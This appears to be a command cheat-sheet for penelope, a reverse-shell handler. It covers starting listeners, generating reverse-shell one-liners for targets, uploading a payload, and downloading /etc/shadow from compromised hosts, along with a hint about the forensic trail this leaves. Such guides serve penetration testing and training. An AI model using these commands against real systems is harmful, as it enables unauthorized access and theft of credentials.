# Introduction

+ penelope is a Python reverse-shell handler that automates the boring stuff: interactive shells, automatic TTY upgrades, logging, and file up/download.
+ Each incoming session gets its own entry; shells include a Ctrl+C-safe PTY, history, and readline niceties (target OS is auto-guessed).
+ Handles multiple simultaneous sessions and re-attaches to any shell after a connection break.
+ Bonus: it can serve files over HTTP for the targets out of the box.

# Commands

1. **Simple listener on all interfaces:**
```bash
$ penelope -lp 5555
```
+ Waits for incoming reverse shells; anything connecting gets an interactive, auto-upgraded shell.

2. **Bind the listener to a specific interface:**
```bash
$ penelope -i tun0 -lp 5555
```
+ Important when you have multiple interfaces/VPNs active.

3. **Generate ready-made reverse-shell one-liners for the victim:**
```bash
$ penelope -l 5555 -a
```
+ Prints bash/Python/nc-style one-liners tuned for this handler's port.

4. **Run pre-defined commands automatically on each new session:**
```bash
$ penelope -lp 5555 -c ./shell_commands.sh
```
+ Collects `ip`/`whoami`-style output automatically on connect.

5. **File upload/download once shells are active:**
```bash
penelope> upload /opt/payload.exe /tmp/
penelope> download /etc/shadow
```

## Options

+ `-i` — bind to a specific interface; `-lp` — listening port for the handler.
+ `-a` — auto-detect + print helpful reverse-shell one-liners.
+ `--no-upgrade` — skip automatic PTY upgrade (some targets break; keep the raw shell).
+ `--single-session` — stop after the first catch instead of multi-session mode.

## Notes

+ Install: no Kali apt package — grab it from github.com/borisov-sa/penelope with `pipx install git+https://github.com/borisov-sa/penelope.git`; Arch: same pipx method or AUR.
+ Needs Python 3.10+; dependency-free install — quick setup.
+ Auto-upgraded shell history lands in `~/.local/share/penelope/` — mind your forensic trail.
+ If the PTY upgrade fails on exotic targets, fall back to `python3 -c 'import pty; pty.spawn("/bin/bash")'` in the raw session.
